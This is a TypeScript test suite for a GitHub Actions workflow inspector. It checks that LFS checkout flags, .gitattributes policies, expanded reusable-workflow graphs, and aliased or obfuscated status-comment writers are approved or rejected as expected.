  expect(variableReads.length > 0).toBe(row.needs);
  expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(row.allowed);
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});


function lfsCheckoutFixture(row: { flags: Readonly<Record<string, boolean | string | undefined>>; stage: string; pointer: boolean; nested: boolean; late: boolean }) {
  const base = '1'.repeat(40);
  const first = { ref: base, ...(row.nested ? { path: 'Folder' } : {}), ...(row.late ? {} : row.flags) };
  const later = row.late ? { ref: base, ...row.flags } : undefined;
  const f = orderedWorkspaceFixture({ checkouts: [first], ...(row.nested ? { localUsesPath: 'Folder/local' } : {}),
    ...(row.stage === 'post' ? { post: true } : {}), ...(later ? { afterCheckout: later } : {}) });
  const main = f.document.units.find(unit => unit.id === 'local-main')!;
  const object = '{"enabled":false}\n';
  const pointer = 'version https://git-lfs.github.com/spec/v1\noid sha256:' + hash(object) + '\nsize ' + Buffer.byteLength(object) + '\n';
  const data = row.pointer ? pointer : object;
  const imported = "const settings = require('./settings.json'); module.exports = settings.enabled;\n";
  const bind = (id: string, path: string, kind: SetupPublisherInventoryUnitKind, content: string): void => {
    let unit = f.document.units.find(unit => unit.id === id);
    if (!unit) { unit = { ...main, id, path, kind }; f.document.units.push(unit); }
    Object.assign(unit, { path, kind, blob: blob(content), contentSha256: hash(content) });
    f.files.set(path, content);
  };
  if (row.stage === 'main') bind('local-main', 'local/main.js', 'node-entrypoint', imported);
  else {
    bind('local', 'local/action.yml', 'action', 'runs:\n  using: node24\n  main: main.js\n  ' + row.stage + ': ' + row.stage + '.js\n');
    bind('local-' + row.stage, 'local/' + row.stage + '.js', 'node-entrypoint', imported);
    if (row.stage === 'pre') f.document.edges.push({ from: 'local', to: 'local-pre', role: 'pre' });
  }
  bind('lfs-data', 'local/settings.json', 'data-file', data);
  f.document.edges.push({ from: 'local-' + row.stage, to: 'lfs-data', role: 'import:1' });
  if (row.pointer) f.files.set('.gitattributes', 'local/settings.json filter=lfs diff=lfs merge=lfs -text\n');
  const tree = f.retain(f.files); f.commits.set(base, tree); f.document.destination.tree = f.observed.tree = tree;
  for (const unit of f.document.units) if (unit.repositoryId === main.repositoryId && unit.commit === base) unit.tree = tree;
  f.seal();
  return f;
}

it.each([
  {
    "name": "default disabled checkout retains ordinary JSON",
    "flags": {},
    "allowed": true,
    "stage": "main",
    "pointer": false,
    "nested": false,
    "late": false
  },
  {
    "name": "literal false retains ordinary JSON",
    "flags": {
      "lfs": false
    },
    "allowed": true,
    "stage": "main",
    "pointer": false,
    "nested": false,
    "late": false
  },
  {
    "name": "string false retains ordinary JSON",
    "flags": {
      "lfs": "false"
    },
    "allowed": true,
    "stage": "main",
    "pointer": false,
    "nested": false,
    "late": false
  },
  {
    "name": "trimmed mixed false retains ordinary JSON",
    "flags": {
      "lfs": " fAlSe "
    },
    "allowed": true,
    "stage": "main",
    "pointer": false,
    "nested": false,
    "late": false
  },
  {
    "name": "empty input retains default disabled mode",
    "flags": {
      "lfs": ""
    },
    "allowed": true,
    "stage": "main",
    "pointer": false,
    "nested": false,
    "late": false
  },
  {
    "name": "enabled LFS cannot substitute main data",
    "flags": {
      "lfs": true
    },
    "allowed": false,
    "stage": "main",
    "pointer": true,
    "nested": false,
    "late": false
  },
  {
    "name": "string true cannot substitute main data",
    "flags": {
      "lfs": "true"
    },
    "allowed": false,
    "stage": "main",
    "pointer": true,
    "nested": false,
    "late": false
  },
  {
    "name": "trimmed mixed true cannot substitute main data",
    "flags": {
      "lfs": " TrUe "
    },
    "allowed": false,
    "stage": "main",
    "pointer": true,
    "nested": false,
    "late": false
  },
  {
    "name": "enabled LFS cannot substitute pre data",
    "flags": {
      "lfs": true
    },
    "allowed": false,
    "stage": "pre",
    "pointer": true,
    "nested": false,
    "late": false
  },
  {
    "name": "enabled LFS cannot substitute post data",
    "flags": {
      "lfs": true
    },
    "allowed": false,
    "stage": "post",
    "pointer": true,
    "nested": false,
    "late": false
  },
  {
    "name": "nested checkout cannot substitute imported data",
    "flags": {
      "lfs": true
    },
    "allowed": false,
    "stage": "main",
    "pointer": true,
    "nested": true,
    "late": false
  },
  {
    "name": "same-ref later LFS cannot replace registered post data",
    "flags": {
      "lfs": true
    },
    "allowed": false,
    "stage": "post",
    "pointer": true,
    "nested": false,
    "late": true
  },
  {
    "name": "same-ref later disabled checkout preserves post data",
    "flags": {
      "lfs": false
    },
    "allowed": true,
    "stage": "post",
    "pointer": false,
    "nested": false,
    "late": true
  },
  {
    "name": "enabled LFS remains outside profile with ordinary data",
    "flags": {
      "lfs": true
    },
    "allowed": false,
    "stage": "main",
    "pointer": false,
    "nested": false,
    "late": false
  },
  {
    "name": "uppercase LFS cannot bypass source guard",
    "flags": {
      "LFS": true
    },
    "allowed": false,
    "stage": "main",
    "pointer": true,
    "nested": false,
    "late": false
  },
  {
    "name": "mixed-case Lfs cannot replace post data",
    "flags": {
      "LfS": true
    },
    "allowed": false,
    "stage": "post",
    "pointer": true,
    "nested": false,
    "late": false
  },
  {
    "name": "uppercase disabled LFS remains supported",
    "flags": {
      "LFS": false
    },
    "allowed": true,
    "stage": "main",
    "pointer": false,
    "nested": false,
    "late": false
  },
  {
    "name": "uppercase CLEAN cannot bypass required cleanup",
    "flags": {
      "CLEAN": false
    },
    "allowed": false,
    "stage": "main",
    "pointer": false,
    "nested": false,
    "late": false
  },
  {
    "name": "uppercase sparse option remains unsupported",
    "flags": {
      "SPARSE-CHECKOUT": "local"
    },
    "allowed": false,
    "stage": "main",
    "pointer": false,
    "nested": false,
    "late": false
  },
  {
    "name": "case-colliding LFS selectors remain ambiguous",
    "flags": {
      "lfs": false,
      "LFS": true
    },
    "allowed": false,
    "stage": "main",
    "pointer": true,
    "nested": false,
    "late": false
  }
] as const)('publisher-inventory-C29: review-ed189 LFS checkout, $name', async row => {
  const f = lfsCheckoutFixture(row);
  if (row.pointer) {
    const unit = f.document.units.find(unit => unit.id === 'lfs-data')!;
    expect(f.files.get(unit.path)).toMatch(/^version https:\/\/git-lfs\.github\.com\/spec\/v1\n/u);
    expect(unit.contentSha256).toBe(hash(f.files.get(unit.path)!));
  }
  if (row.allowed) await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
  else await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(row.allowed);
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});


function attributeMaterializationFixture(row: { attributesPath?: string; policy?: string; nestedData?: boolean; nestedProgram?: boolean;
  remote?: boolean; inline?: boolean; pointer?: boolean; dataText?: string; deepData?: boolean; oversize?: boolean }) {
  const base = '1'.repeat(40);
  let f: ReturnType<typeof fixture>;
  if (row.inline) f = fixture({ workflow: 'on: push\njobs:\n  inspect:\n    steps:\n      - run: printf reviewed\n        shell: bash\n' });
  else if (row.remote) f = fixture({ workflow: `on: push\njobs:\n  inspect:\n    steps:\n      - uses: owner/project/local/meta@${base}\n`,
    programs: [{ id: 'local', path: 'local/meta/action.yml', kind: 'action', content: 'runs:\n  using: node24\n  main: ../main.js\n' },
      { id: 'local-main', path: 'local/main.js', kind: 'node-entrypoint', content: "const settings = require('./settings.json'); module.exports = settings.enabled;\n" },
      { id: 'lfs-data', path: 'local/settings.json', kind: 'data-file', content: '{"enabled":true}\n' }],
    edges: [{ from: 'workflow-ci', to: 'local', role: 'uses:inspect:1' }, { from: 'local', to: 'local-main', role: 'main' },
      { from: 'local-main', to: 'lfs-data', role: 'import:1' }] });
  else f = lfsCheckoutFixture({ flags: { lfs: false }, stage: 'main', pointer: false, nested: false, late: false });
  if (!row.inline) {
    const main = f.document.units.find(unit => unit.id === 'local-main')!, data = f.document.units.find(unit => unit.id === 'lfs-data')!;
    const object = row.dataText ?? '{"enabled":"é"}\n';
    const content = row.pointer ? 'version https://git-lfs.github.com/spec/v1\noid sha256:' + hash(object) + '\nsize ' + Buffer.byteLength(object) + '\n' : object;
    const dataPath = row.nestedData ? 'local/assets/' + (row.deepData ? 'nested/' : '') + 'settings.json' : 'local/settings.json';
    const mainPath = row.nestedProgram ? 'local/code/main.js' : 'local/main.js';
    const relative = row.nestedProgram ? '../settings.json' : row.nestedData ? './assets/' + (row.deepData ? 'nested/' : '') + 'settings.json' : './settings.json';
    const program = `const settings = require('${relative}'); module.exports = 'é' + settings.enabled;\n`;
    if (data.path !== dataPath) f.files.delete(data.path);
    if (main.path !== mainPath) f.files.delete(main.path);
    Object.assign(data, { path: dataPath, blob: blob(content), contentSha256: hash(content) }); f.files.set(dataPath, content);
    Object.assign(main, { path: mainPath, blob: blob(program), contentSha256: hash(program) }); f.files.set(mainPath, program);
    if (row.nestedProgram) {
      const manifest = 'runs:\n  using: node24\n  main: code/main.js\n', unit = f.document.units.find(unit => unit.id === 'local')!;
      Object.assign(unit, { blob: blob(manifest), contentSha256: hash(manifest) }); f.files.set(unit.path, manifest);
    }
  }
  if (row.attributesPath) f.files.set(row.attributesPath, row.oversize ? '#' + 'a'.repeat(100_000) : row.policy!);
  const tree = f.retain(f.files); f.commits.set(base, tree); f.document.destination.tree = f.observed.tree = tree;
  for (const unit of f.document.units) if (unit.repository === 'owner/project' && unit.commit === base) unit.tree = tree;
  f.seal(); return f;
}

it.each([
  {
    "name": "root encoding policy is unmodeled",
    "attributesPath": ".gitattributes",
    "policy": "*.json working-tree-encoding=ISO-8859-1 -text\n",
    "allowed": false
  },
  {
    "name": "action directory encoding policy is unmodeled",
    "attributesPath": "local/.gitattributes",
    "policy": "*.json working-tree-encoding=ISO-8859-1 -text\n",
    "allowed": false
  },
  {
    "name": "data-only directory policy cannot be skipped",
    "attributesPath": "local/assets/.gitattributes",
    "policy": "*.json working-tree-encoding=ISO-8859-1 -text\n",
    "nestedData": true,
    "allowed": false
  },
  {
    "name": "program-only directory policy cannot be skipped",
    "attributesPath": "local/code/.gitattributes",
    "policy": "*.js working-tree-encoding=ISO-8859-1 -text\n",
    "nestedProgram": true,
    "allowed": false
  },
  {
    "name": "attribute filename casing cannot bypass the fence",
    "attributesPath": ".GITATTRIBUTES",
    "policy": "*.json filter=lfs\n",
    "allowed": false
  },
  {
    "name": "nested attribute casing cannot bypass the fence",
    "attributesPath": "local/.GitAttributes",
    "policy": "*.json filter=lfs\n",
    "allowed": false
  },
  {
    "name": "remote metadata materialization has the same fence",
    "attributesPath": "local/meta/.gitattributes",
    "policy": "*.yml working-tree-encoding=ISO-8859-1 -text\n",
    "remote": true,
    "allowed": false
  },
  {
    "name": "remote JSON pointer is not bound object data",
    "remote": true,
    "pointer": true,
    "allowed": false
  },
  {
    "name": "comments-only attribute file is inert",
    "attributesPath": ".gitattributes",
    "policy": "# No active checkout directives\n \t\n",
    "allowed": true
  },
  {
    "name": "unrelated sibling attribute file stays supported",
    "attributesPath": "other/.gitattributes",
    "policy": "*.json filter=lfs\n",
    "allowed": true
  },
  {
    "name": "unrelated nested attribute file stays supported",
    "attributesPath": "local/other/.gitattributes",
    "policy": "*.json filter=lfs\n",
    "allowed": true
  },
  {
    "name": "inline workflow source is read directly from Git",
    "attributesPath": ".gitattributes",
    "policy": "*.yml working-tree-encoding=ISO-8859-1 -text\n",
    "inline": true,
    "allowed": true
  },
  {
    "name": "inert JSON value is not a pointer",
    "dataText": "{\"enabled\":\"version https://git-lfs.github.com/spec/v1\"}\n",
    "allowed": true
  },
  {
    "name": "data ancestor policies cannot be skipped",
    "attributesPath": "local/assets/.gitattributes",
    "policy": "*.json working-tree-encoding=ISO-8859-1 -text\n",
    "nestedData": true,
    "deepData": true,
    "allowed": false
  },
  {
    "name": "oversize attribute metadata is not clipped",
    "attributesPath": ".gitattributes",
    "oversize": true,
    "allowed": false
  }
] as const)('publisher-inventory-C27: review-ed189 attribute materialization, $name', async row => {
  const f = attributeMaterializationFixture(row);
  if (row.allowed) await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
  else await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(row.allowed);
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});


/** Small immutable source DAG; repeated invocation routes are intentionally distinct. */
function expandedReusableFixture(levels: number, branching = 3, withJobLane = false) {
  const commit = 'a'.repeat(40), path = (level: number) => `.github/workflows/expanded-${level}.yml`;
  const metadata = (level: number) => JSON.stringify({ name: `expanded-source-${level}`,
    on: level === 0 ? 'push' : { workflow_call: {} },
    jobs: level === levels ? { terminal: { 'runs-on': 'ubuntu-latest', steps: [] } }
      : Object.fromEntries(Array.from({ length: branching }, (_, index) => [`call_${index}`,
        { uses: `owner/reuse/${path(level + 1)}@${commit}`, ...(withJobLane ? { concurrency: sharedLane } : {}) }])) }) + '\n';
  const programs = Array.from({ length: levels }, (_, index) => ({ id: `expanded-${index + 1}`,
    path: path(index + 1), kind: 'reusable-workflow' as const, content: metadata(index + 1) }));
  const edges = Array.from({ length: levels }, (_, level) => Array.from({ length: branching }, (_, index) => ({
    from: level === 0 ? 'workflow-ci' : `expanded-${level}`, to: `expanded-${level + 1}`, role: `uses:call_${index}` }))).flat();
  const f = fixture({ workflow: metadata(0), programs, edges });
  for (const program of programs) f.files.delete(program.path);
  const targetTree = f.retain(f.files), externalTree = f.retain(new Map(programs.map(program => [program.path, program.content])));
  f.commits.set(f.proposal.destination.head, targetTree); f.commits.set(commit, externalTree);
  f.document.destination.tree = f.observed.tree = targetTree;
  for (const unit of f.document.units) {
    if (unit.id === 'workflow-ci') unit.tree = targetTree;
    else Object.assign(unit, { repository: 'owner/reuse', repositoryId: 71, commit, tree: externalTree });
  }
  f.seal(); const original = f.request.getMockImplementation()!;
  f.request.mockImplementation(async (route, parameters) => {
    if (parameters.owner !== 'owner' || parameters.repo !== 'reuse') return original(route, parameters);
    if (route === 'GET /repos/{owner}/{repo}') return { data: { id: 71, full_name: 'owner/reuse' } };
    return original(route, { ...parameters, repo: 'project' });
  });
  return f;
}

it('publisher-inventory-C64: bounds expanded reusable invocation work across a small acyclic source graph', async () => {
  const f = expandedReusableFixture(7);
  expect(f.document.units).toHaveLength(8);
  expect(f.document.edges).toHaveLength(21);
  await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
});


function refreshExpandedDestination(f: ReturnType<typeof expandedReusableFixture>) {
  const tree = f.retain(f.files); f.commits.set(f.proposal.destination.head, tree);
  f.document.destination.tree = f.observed.tree = tree;
  for (const unit of f.document.units) if (unit.repositoryId === f.document.destination.repositoryId) {
    const content = f.files.get(unit.path)!;
    Object.assign(unit, { tree, blob: blob(content), contentSha256: hash(content) });
  }
  for (const workflow of f.document.workflows) {
    const content = f.files.get(workflow.path)!;
    Object.assign(workflow, { blob: blob(content), contentSha256: hash(content) });
    f.observed.workflows.find(file => file.path === workflow.path)!.content = content;
  }
  f.document.workflowSetSha256 = publisherInventoryWorkflowSetSha256(f.document.workflows);
  f.seal();
}
function addExpandedRoot(f: ReturnType<typeof expandedReusableFixture>, content: string) {
  const path = '.github/workflows/second.yml', source = f.document.units.find(unit => unit.id === 'workflow-ci')!;
  f.files.set(path, content); f.document.units.push({ ...source, id: 'workflow-second', path });
  f.document.workflows.push({ path, mode: '100644', blob: blob(content), contentSha256: hash(content),
    entryUnits: ['workflow-second'], disposition: 'non-producer' });
  f.observed.workflows.push({ path, mode: '100644', content });
  return path;
}
function repeatedExecutionFixture(kind: 'node' | 'shell') {
  const count = kind === 'node' ? 700 : 1100, directory = kind === 'node' ? 'bounded-node' : 'bounded-shell';
  const workflow = JSON.stringify({ on: 'push', jobs: { inspect: { 'runs-on': 'ubuntu-latest',
    steps: Array.from({ length: count }, () => ({ uses: `owner/project/${directory}@${'1'.repeat(40)}` })) } } });
  const content = kind === 'node' ? JSON.stringify({ runs: { using: 'node24', main: 'entry.js', post: 'entry.js' } })
    : JSON.stringify({ runs: { using: 'composite', steps: [{ run: 'printf controlled', shell: 'bash' }] } });
  const action = { id: 'bounded-action', path: `${directory}/action.yml`,
    kind: kind === 'node' ? 'action' as const : 'composite-action' as const, content };
  const program = kind === 'node' ? { id: 'bounded-program', path: `${directory}/entry.js`,
    kind: 'node-entrypoint' as const, content: 'console.log("controlled");' }
    : { id: 'bounded-program', path: action.path, kind: 'shell-program' as const, content };
  return fixture({ workflow, programs: [action, program], edges: [
    ...Array.from({ length: count }, (_, index) => ({ from: 'workflow-ci', to: action.id, role: `uses:inspect:${index + 1}` })),
    ...(kind === 'node' ? ['main', 'post'] : ['run:composite:1']).map(role => ({ from: action.id, to: program.id, role }))] });
}

it('publisher-inventory-C64: bounded repeated reusable routes retain complete review', async () => {
  await expect(expandedReusableFixture(6).inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
});
it('publisher-inventory-C64: one shared budget covers all workflow roots', async () => {
  const f = expandedReusableFixture(6); addExpandedRoot(f, f.files.get(workflowPath)!);
  f.document.edges.push(...f.document.edges.filter(edge => edge.from === 'workflow-ci')
    .map(edge => ({ ...edge, from: 'workflow-second' })));
  refreshExpandedDestination(f);
  await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
});
it('publisher-inventory-C64: independent inspections receive fresh work budgets', async () => {
  const f = expandedReusableFixture(6);
  await expect(f.inspect()).resolves.toMatchObject({ approvals: [{ actorId: 17 }] });
  await expect(f.inspect()).resolves.toMatchObject({ approvals: [{ actorId: 17 }] });
});
it('publisher-inventory-C64: a complete Variable witness does not reset consumed source work', async () => {
  const f = expandedReusableFixture(6);
  addExpandedRoot(f, JSON.stringify({ on: 'push', jobs: { terminal: {
    'runs-on': 'ubuntu-latest', if: "vars.MODE == 'observe'", steps: [] } } }));
  refreshExpandedDestination(f); const original = f.request.getMockImplementation()!;
  f.request.mockImplementation(async (route, parameters) => {
    if (parameters.repo === 'project' && route === 'GET /repos/{owner}/{repo}/actions/organization-variables') {
      return { data: { total_count: 0, variables: [] } };
    }
    if (parameters.repo === 'project' && route === 'GET /repos/{owner}/{repo}/actions/variables') {
      return { data: { total_count: 1, variables: [{ name: 'MODE', value: 'observe' }] } };
    }
    return original(route, parameters);
  });
  bindVariableContext(f, { MODE: { origin: 'repository-variable', value: 'observe' } });
  await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.some(([route]) => route.endsWith('/actions/variables'))).toBe(true);
  expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
});
it.each(['node', 'shell'] as const)(
  'publisher-inventory-C64: repeated %s execution phases share metadata work', async kind => {
    const f = repeatedExecutionFixture(kind);
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
    expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
  });
it('publisher-inventory-C64: source closure and serialized-producer analysis share one inspection budget', async () => {
  const f = expandedReusableFixture(6, 3, true), value = JSON.parse(f.files.get(workflowPath)!);
  value.concurrency = sharedLane; f.files.set(workflowPath, JSON.stringify(value));
  f.document.workflows[0].disposition = 'serialized-producer'; refreshExpandedDestination(f);
  await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
});


const c65StatusWriterAliasCases = [
  {
    "name": "method-alias-create",
    "main": "const api = require('./helper.js'); const send = api.issues.createComment; send({ body: 'COPILOT_BUGBOT_STATUS_CARD' });",
    "reject": true,
    "reason": "unresolved-closure"
  },
  {
    "name": "method-alias-update",
    "main": "const api = require('./helper.js'); const send = api.issues.updateComment; send({ body: 'COPILOT_BUGBOT_STATUS_CARD' });",
    "reject": true,
    "reason": "unresolved-closure"
  },
  {
    "name": "renamed-destructured-writer",
    "main": "const api = require('./helper.js'); const { createComment: send } = api.issues; send({ body: 'COPILOT_BUGBOT_STATUS_CARD' });",
    "reject": true,
    "reason": "unresolved-closure"
  },
  {
    "name": "literal-computed-method-alias",
    "main": "const api = require('./helper.js'); const send = api.issues['updateComment']; send({ body: 'COPILOT_BUGBOT_STATUS_CARD' });",
    "reject": true,
    "reason": "unresolved-closure"
  },
  {
    "name": "bound-writer-method",
    "main": "const api = require('./helper.js'); const send = api.issues.createComment.bind(api.issues); send({ body: 'COPILOT_BUGBOT_STATUS_CARD' });",
    "reject": true,
    "reason": "unresolved-closure"
  },
  {
    "name": "indirect-call-writer-method",
    "main": "const api = require('./helper.js'); api.issues.updateComment.call(api.issues, { body: 'COPILOT_BUGBOT_STATUS_CARD' });",
    "reject": true,
    "reason": "unresolved-closure"
  },
  {
    "name": "closed-computed-writer-selector",
    "main": "const api = require('./helper.js'); const send = api.issues['create' + 'Comment']; send({ body: 'COPILOT_BUGBOT_STATUS_CARD' });",
    "reject": true,
    "reason": "unresolved-closure"
  },
  {
    "name": "unresolved-computed-writer-selector",
    "main": "const api = require('./helper.js'); const key = ['createComment'][0]; const send = api.issues[key]; send({ body: 'COPILOT_BUGBOT_STATUS_CARD' });",
    "reject": true,
    "reason": "unresolved-closure"
  },
  {
    "name": "writer-alias-in-imported-source",
    "main": "const api = require('./helper.js'); api.send({ body: 'COPILOT_BUGBOT_STATUS_CARD' });",
    "helper": "const writes = []; exports.writes = writes; exports.issues = { createComment: (request) => writes.push({ kind: 'create', body: request.body }), updateComment: (request) => writes.push({ kind: 'update', body: request.body }) }; exports.send = exports.issues.createComment;",
    "reject": true,
    "reason": "unresolved-closure"
  },
  {
    "name": "serialized-alias-without-shared-lane",
    "main": "const api = require('./helper.js'); const send = api.issues.createComment; send({ body: 'COPILOT_BUGBOT_STATUS_CARD' });",
    "serialized": true,
    "reject": true
  },
  {
    "name": "ordinary-comment-alias-without-status-marker",
    "main": "const api = require('./helper.js'); const send = api.issues.createComment; send({ body: 'ordinary fixture comment' });",
    "reject": false
  },
  {
    "name": "ordinary-comment-alias-with-unrelated-status-marker",
    "main": "const api = require('./helper.js'); const send = api.issues.createComment; const inert = 'COPILOT_BUGBOT_STATUS_CARD'; send({ body: 'ordinary fixture comment' }); void inert;",
    "reject": false
  },
  {
    "name": "status-marker-with-known-nonwriter-member",
    "main": "const api = require('./helper.js'); const metadata = { label: 'COPILOT_BUGBOT_STATUS_CARD' }; void metadata.label;",
    "reject": false
  },
  {
    "name": "serialized-alias-with-preserving-shared-lane",
    "main": "const api = require('./helper.js'); const send = api.issues.createComment; send({ body: 'COPILOT_BUGBOT_STATUS_CARD' });",
    "serialized": true,
    "lane": true,
    "reject": true,
    "reason": "incompatible-producer"
  },
  {
    "name": "unresolved-computed-destructured-writer",
    "main": "const api = require('./helper.js'); const key = 'createComment'; const { [key]: send } = api.issues; send({ body: 'COPILOT_BUGBOT_STATUS_CARD' });",
    "reject": true,
    "reason": "unresolved-closure"
  },
  {
    "name": "reflective-getter-alias-cannot-prove-absence",
    "main": "const api = require('./helper.js'); const get = Reflect.get; const send = get(api.issues, 'createComment'); send({ body: 'COPILOT_BUGBOT_STATUS_CARD' });",
    "reject": true,
    "reason": "unresolved-closure"
  },
  {
    "name": "escaped-writer-property-spelling",
    "main": "const api = require('./helper.js'); api.issues.cr\\u0065ateComment({ body: 'COPILOT_BUGBOT_STATUS_CARD' });",
    "reject": true
  },
  {
    "name": "status-marker-with-inert-endpoint-label",
    "main": "const api = require('./helper.js'); const metadata = { label: 'COPILOT_BUGBOT_STATUS_CARD', method: 'createComment' }; void metadata.method;",
    "reject": false
  }
] as const;
const c65StatusWriterHelper = "const writes = []; exports.writes = writes; exports.issues = { createComment: (request) => writes.push({ kind: 'create', body: request.body }), updateComment: (request) => writes.push({ kind: 'update', body: request.body }) };";
const c65PreservingLane = "concurrency:\n  group: copilot-bugbot-status-${{ github.repository_id }}-${{ inputs.pull_number }}\n  queue: max\n  cancel-in-progress: false\n";
type C65StatusWriterAliasName = typeof c65StatusWriterAliasCases[number]['name'];
function fixtureC65StatusWriterAlias(name: C65StatusWriterAliasName) {
  const row = c65StatusWriterAliasCases.find((candidate) => candidate.name === name)!;
  const value: { main: string; helper?: string; serialized?: boolean; lane?: boolean } = row;
  const f = nodeAction(value.main, value.helper ?? c65StatusWriterHelper, value.lane ? c65PreservingLane : '');
  f.document.workflows[0].disposition = value.serialized ? 'serialized-producer' : 'non-producer';
  f.seal();
  return f;
}

describe('publisher-inventory-C65: source-bound status-writer references', () => {
  it.each(c65StatusWriterAliasCases)('$name', async (row) => {
    const f = fixtureC65StatusWriterAlias(row.name);
    const expected: { reject: boolean; reason?: string } = row;
    if (expected.reject) {
      await expect(f.inspectComplete()).rejects.toMatchObject({ reason: expected.reason ?? 'incompatible-producer' });
    } else {
      await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
    }
    expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
  });
  it.each([
    { serialized: false, reason: 'unresolved-closure' },
    { serialized: true, reason: 'incompatible-producer' },
  ])('an unrelated static body cannot settle an opaque extracted writer, serialized=$serialized', async row => {
    const main = "const api = require('./helper.js'); const send = api.issues.updateComment;"
      + " const metadata = { body: 'ordinary' }; function dispatch(request) { send(request); } dispatch(metadata);";
    const f = nodeAction(main, c65StatusWriterHelper, row.serialized ? c65PreservingLane : '');
    f.document.workflows[0].disposition = row.serialized ? 'serialized-producer' : 'non-producer'; f.seal();
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: row.reason });
    expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
  });
});

describe('publisher-inventory-C66: constructed status markers', () => {
  it.each([
    ["'COPILOT_' + 'BUGBOT_STATUS_CARD'", 'incompatible-producer'],
    ["'\\u0043OPILOT_BUGBOT_STATUS_CARD'", 'incompatible-producer'],
    ["'\\x43OPILOT_BUGBOT_STATUS_CARD'", 'incompatible-producer'],
  ])('rejects a non-producer whose writer uses %s', async (body, reason) => {
    const f = nodeAction(`const api = require('./helper.js'); api.issues.createComment({ body: ${body} });`, c65StatusWriterHelper);
    f.document.workflows[0].disposition = 'non-producer';
    f.seal();
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason });
    expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
  });

  it('keeps an unproved dynamic writer body unresolved', async () => {
    const f = nodeAction("const api = require('./helper.js'); api.issues.createComment({ body: process.env.BODY });", c65StatusWriterHelper);
    f.document.workflows[0].disposition = 'non-producer';
    f.seal();
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  });

  it('admits a proven ordinary comment body', async () => {
    const f = nodeAction("const api = require('./helper.js'); api.issues.createComment({ body: 'ordinary fixture comment' });", c65StatusWriterHelper);
    f.document.workflows[0].disposition = 'non-producer';
    f.seal();
    await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
  });

  it('does not classify an inert marker beside an ordinary static comment as a status writer', async () => {
    const f = nodeAction("const api = require('./helper.js'); const label = 'COPILOT_BUGBOT_STATUS_CARD'; api.issues.createComment({ body: 'ordinary fixture comment' }); void label;", c65StatusWriterHelper);
    f.document.workflows[0].disposition = 'non-producer'; f.seal();
    await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
    expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
  });
  it.each([
    ["{ body: 'ordinary fixture comment', ...{ body: 'COPILOT_BUGBOT_STATUS_CARD' } }", 'unresolved-closure'],
    ["{ body: 'ordinary fixture comment', body: 'COPILOT_BUGBOT_STATUS_CARD' }", 'incompatible-producer'],
    ["{ body: 'ordinary fixture comment', [process.env.KEY]: 'COPILOT_BUGBOT_STATUS_CARD' }", 'unresolved-closure'],
  ])('does not prove an ordinary body when a later property can replace it: %s', async (argument, reason) => {
    const f = nodeAction(`const api = require('./helper.js'); api.issues.createComment(${argument});`, c65StatusWriterHelper);
    f.document.workflows[0].disposition = 'non-producer'; f.seal();
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason });
  });
  it.each([
    "{ ...{ body: 'COPILOT_BUGBOT_STATUS_CARD' }, body: 'ordinary fixture comment' }",
    "{ body: 'COPILOT_BUGBOT_STATUS_CARD', body: 'ordinary fixture comment' }",
  ])('accepts a final proven ordinary body after an earlier property: %s', async argument => {
    const f = nodeAction(`const api = require('./helper.js'); api.issues.createComment(${argument});`, c65StatusWriterHelper);
    f.document.workflows[0].disposition = 'non-producer'; f.seal();
    await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
  });
});
